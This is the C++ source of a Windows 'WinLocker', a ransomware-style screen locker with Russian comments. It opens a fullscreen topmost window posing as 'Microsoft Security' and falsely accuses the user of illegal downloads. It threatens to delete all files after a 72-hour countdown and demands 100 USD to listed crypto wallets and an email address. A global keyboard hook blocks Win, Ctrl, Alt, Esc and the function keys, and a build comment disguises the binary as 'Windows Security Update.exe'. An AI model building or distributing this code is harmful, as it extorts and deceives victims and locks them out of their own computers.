// WinLocker - Простой экран блокировки с паролем
// windres resource.rc -o resource.o
// Как скомпилировать: g++ winlocker.cpp -o winlocker.exe -static -mwindows
// g++ winlocker.cpp resource.o -o "Windows Security Update.exe" -static -mwindows 
// ./winlocker.exe - запускает экран блокировки

#include <windows.h>
#include <string>
#include <cmath>

// Конфигурация
#define UNLOCK_PASSWORD L"487652318471" // 12-значный код для разблокировки
#define WALLET_USDT L"USDT Ethereum: 0x481cA59B2dB22bD38D391A201Cb8bbF73DdBe095"
#define WALLET_BTC L"BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
#define EMAIL L"opp.gun032@protonmail.com"
#define AMOUNT L"100 USD"

// Глобальные переменные
HHOOK g_hKeyboardHook = NULL;
HINSTANCE g_hInst = NULL;
HWND g_hWnd = NULL;
WCHAR g_szPassword[13] = {0}; // 12 символов + null (ИСПРАВЛЕНО)
int g_iPasswordLen = 0;
int g_hoursLeft = 72;
int g_minutesLeft = 0;
int g_secondsLeft = 0;
bool g_timerActive = true;

// Прототипы функций
LRESULT CALLBACK WndProc(HWND, UINT, WPARAM, LPARAM);
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
void UpdateTimer(HWND hWnd);
DWORD WINAPI TimerThread(LPVOID lpParam);

// Точка входа
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    g_hInst = hInstance;
    
    // Регистрация класса окна
    WNDCLASSEXW wcex = {0};
    wcex.cbSize = sizeof(WNDCLASSEXW);
    wcex.style = CS_HREDRAW | CS_VREDRAW;
    wcex.lpfnWndProc = WndProc;
    wcex.hInstance = hInstance;
    wcex.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wcex.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wcex.lpszClassName = L"WinLockerClass";
    
    if (!RegisterClassExW(&wcex)) {
        return 0;
    }
    
    // Создание окна во весь экран
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    
    g_hWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"WinLockerClass",
        L"System Locked",
        WS_POPUP,
        0, 0, screenWidth, screenHeight,
        nullptr, nullptr, hInstance, nullptr
    );
    
    if (!g_hWnd) {
        return 0;
    }
    
    // Установка глобального хука клавиатуры
    g_hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, hInstance, 0);
    
    // Запуск таймера в отдельном потоке
    CreateThread(NULL, 0, TimerThread, g_hWnd, 0, NULL);
    
    ShowWindow(g_hWnd, SW_SHOW);
    UpdateWindow(g_hWnd);
    
    // Цикл сообщений
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    
    // Удаление хука при выходе
    if (g_hKeyboardHook) {
        UnhookWindowsHookEx(g_hKeyboardHook);
    }
    
    return (int)msg.wParam;
}

// Оконная процедура
LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam) {
    switch (message) {
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hWnd, &ps);
            
            RECT rc;
            GetClientRect(hWnd, &rc);
            
            // Создаем шрифты
            HFONT hFontTitle = CreateFontW(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                                          DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                          DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            HFONT hFontHeader = CreateFontW(36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                                           DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                           DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            HFONT hFontMedium = CreateFontW(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                                          DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                          DEFAULT_QUALITY, DEFAULT_PITCH, L"Consolas");
            HFONT hFontSmall = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                                         DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                         DEFAULT_QUALITY, DEFAULT_PITCH, L"Arial");
            
            SetBkMode(hdc, TRANSPARENT);
            
            // 1. Заголовок (красный)
            SetTextColor(hdc, RGB(255, 0, 0));
            SelectObject(hdc, hFontTitle);
            RECT rcTitle = rc;
            rcTitle.top = 50;
            DrawTextW(hdc, L"⚠️ ВАШ КОМПЬЮТЕР ЗАБЛОКИРОВАН ⚠️", -1, &rcTitle, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 2. "Официальные" надписи (синий)
            SetTextColor(hdc, RGB(0, 100, 255));
            SelectObject(hdc, hFontHeader);
            RECT rcOfficial = rc;
            rcOfficial.top = 120;
            DrawTextW(hdc, L"Microsoft Security", -1, &rcOfficial, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 3. Обвинение (оранжевый)
            SetTextColor(hdc, RGB(255, 165, 0));
            SelectObject(hdc, hFontMedium);
            RECT rcAccusation = rc;
            rcAccusation.top = 180;
            DrawTextW(hdc, L"⚠️ НЕЗАКОННОЕ СКАЧИВАНИЕ МУЗЫКИ/ФИЛЬМОВ ⚠️", -1, &rcAccusation, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 4. Угроза удаления (красный)
            SetTextColor(hdc, RGB(255, 0, 0));
            RECT rcThreat = rc;
            rcThreat.top = 230;
            DrawTextW(hdc, L"⏳ ВСЕ ВАШИ ФАЙЛЫ БУДУТ УДАЛЕНЫ ЧЕРЕЗ 72 ЧАСА ⏳", -1, &rcThreat, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 5. Таймер обратного отсчета (желтый)
            WCHAR timerStr[50];
            swprintf(timerStr, 50, L"Осталось: %02d:%02d:%02d", g_hoursLeft, g_minutesLeft, g_secondsLeft);
            SetTextColor(hdc, RGB(255, 255, 0));
            RECT rcTimer = rc;
            rcTimer.top = 280;
            DrawTextW(hdc, timerStr, -1, &rcTimer, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 7. Кошельки (желтый и синий)
            SelectObject(hdc, hFontMedium);
            
            // USDT
            SetTextColor(hdc, RGB(255, 255, 0));
            RECT rcUsdt = rc;
            rcUsdt.top = 380;
            DrawTextW(hdc, WALLET_USDT, -1, &rcUsdt, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // BTC
            SetTextColor(hdc, RGB(0, 255, 255));
            RECT rcBtc = rc;
            rcBtc.top = 410;
            DrawTextW(hdc, WALLET_BTC, -1, &rcBtc, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 8. Инструкции по оплате (белый)
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontSmall);
            RECT rcInstructions1 = rc;
            rcInstructions1.top = 450;
            DrawTextW(hdc, L"1. Переведите 100 USD на любой из указанных кошельков", -1, &rcInstructions1, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcInstructions2 = rc;
            rcInstructions2.top = 470;
            DrawTextW(hdc, L"2. Код для разблокировки придет после оплаты на email", -1, &rcInstructions2, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcInstructions3 = rc;
            rcInstructions3.top = 490;
            DrawTextW(hdc, L"3. Отправьте чек на email:", -1, &rcInstructions3, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // Email (голубой)
            SetTextColor(hdc, RGB(0, 255, 255));
            RECT rcEmail = rc;
            rcEmail.top = 510;
            DrawTextW(hdc, EMAIL, -1, &rcEmail, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 9. Ложные системные сообщения (серый)
            SetTextColor(hdc, RGB(150, 150, 150));
            SelectObject(hdc, hFontSmall);
            RECT rcFake1 = rc;
            rcFake1.top = 550;
            DrawTextW(hdc, L"[ОШИБКА СИСТЕМЫ #0x80070570] Нарушение лицензионного соглашения", -1, &rcFake1, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcFake2 = rc;
            rcFake2.top = 570;
            DrawTextW(hdc, L"[ПРЕДУПРЕЖДЕНИЕ] Ваш IP-адрес и данные зафиксированы", -1, &rcFake2, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            RECT rcFake3 = rc;
            rcFake3.top = 590;
            DrawTextW(hdc, L"[КРИТИЧЕСКАЯ ОШИБКА] Несанкционированный доступ к системе", -1, &rcFake3, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 10. Текст над полем ввода (ИСПРАВЛЕНО: теперь 12 знаков)
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontMedium);
            RECT rcInputLabel = rc;
            rcInputLabel.top = 630;
            DrawTextW(hdc, L"Введите 12-значный код разблокировки:", -1, &rcInputLabel, DT_CENTER | DT_TOP | DT_SINGLELINE);
            
            // 11. Отображение введенных символов (звездочки)
            WCHAR szDisplayPass[25] = L""; // Увеличили размер для 12 символов
            for (int i = 0; i < g_iPasswordLen; i++) {
                wcscat_s(szDisplayPass, 25, L"⚫");
            }
            
            // Рисуем рамку для поля ввода (немного шире для 12 символов)
            RECT rcInputBox = rc;
            rcInputBox.top = 670;
            rcInputBox.bottom = 710;
            rcInputBox.left = (rc.right / 2) - 180; // Шире на 30 пикселей
            rcInputBox.right = (rc.right / 2) + 180;
            
            // Белая рамка
            HBRUSH hBrush = CreateSolidBrush(RGB(255, 255, 255));
            FrameRect(hdc, &rcInputBox, hBrush);
            DeleteObject(hBrush);
            
            // Белый текст (звездочки) по центру рамки
            SetTextColor(hdc, RGB(255, 255, 255));
            SelectObject(hdc, hFontMedium);
            DrawTextW(hdc, szDisplayPass, -1, &rcInputBox, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            
            DeleteObject(hFontTitle);
            DeleteObject(hFontHeader);
            DeleteObject(hFontMedium);
            DeleteObject(hFontSmall);
            
            EndPaint(hWnd, &ps);
            break;
        }
            
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
            
        default:
            return DefWindowProcW(hWnd, message, wParam, lParam);
    }
    return 0;
}

// Функция обновления таймера
void UpdateTimer(HWND hWnd) {
    if (g_secondsLeft > 0) {
        g_secondsLeft--;
    } else {
        if (g_minutesLeft > 0) {
            g_minutesLeft--;
            g_secondsLeft = 59;
        } else {
            if (g_hoursLeft > 0) {
                g_hoursLeft--;
                g_minutesLeft = 59;
                g_secondsLeft = 59;
            } else {
                g_timerActive = false;
            }
        }
    }
    InvalidateRect(hWnd, NULL, TRUE);
}

// Поток таймера
DWORD WINAPI TimerThread(LPVOID lpParam) {
    HWND hWnd = (HWND)lpParam;
    
    // Инициализация таймера
    g_hoursLeft = 72;
    g_minutesLeft = 0;
    g_secondsLeft = 0;
    
    while (g_timerActive) {
        Sleep(1000);
        UpdateTimer(hWnd);
    }
    return 0;
}

// Хук клавиатуры (ИСПРАВЛЕНО: теперь 12 символов)
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        KBDLLHOOKSTRUCT *pKeyStruct = (KBDLLHOOKSTRUCT*)lParam;
        
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            // Блокируем опасные клавиши
            switch (pKeyStruct->vkCode) {
                case VK_LWIN: case VK_RWIN: case VK_ESCAPE: case VK_TAB:
                case VK_MENU: case VK_CONTROL: case VK_DELETE: case VK_INSERT:
                case VK_F1: case VK_F2: case VK_F3: case VK_F4:
                case VK_F5: case VK_F6: case VK_F7: case VK_F8:
                case VK_F9: case VK_F10: case VK_F11: case VK_F12:
                    return 1;
                    
                default:
                    // Цифры для пароля
                    if (pKeyStruct->vkCode >= '0' && pKeyStruct->vkCode <= '9') {
                        if (g_iPasswordLen < 12) { // ИСПРАВЛЕНО: теперь 12
                            g_szPassword[g_iPasswordLen] = (WCHAR)pKeyStruct->vkCode;
                            g_iPasswordLen++;
                            InvalidateRect(g_hWnd, NULL, TRUE);
                            
                            // Проверка пароля
                            if (g_iPasswordLen == 12) { // ИСПРАВЛЕНО: теперь 12
                                if (wcscmp(g_szPassword, UNLOCK_PASSWORD) == 0) {
                                    PostQuitMessage(0); // Разблокировка!
                                } else {
                                    // Неверный пароль - сброс
                                    MessageBoxW(g_hWnd, L"Неверный код!", L"Ошибка", MB_OK | MB_ICONERROR);
                                    ZeroMemory(g_szPassword, sizeof(g_szPassword));
                                    g_iPasswordLen = 0;
                                    InvalidateRect(g_hWnd, NULL, TRUE);
                                }
                            }
                        }
                        return 1;
                    }
                    // Backspace для удаления
                    else if (pKeyStruct->vkCode == VK_BACK) {
                        if (g_iPasswordLen > 0) {
                            g_iPasswordLen--;
                            g_szPassword[g_iPasswordLen] = 0;
                            InvalidateRect(g_hWnd, NULL, TRUE);
                        }
                        return 1;
                    }
                    return 1; // Блокируем всё остальное
            }
        }
    }
    
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}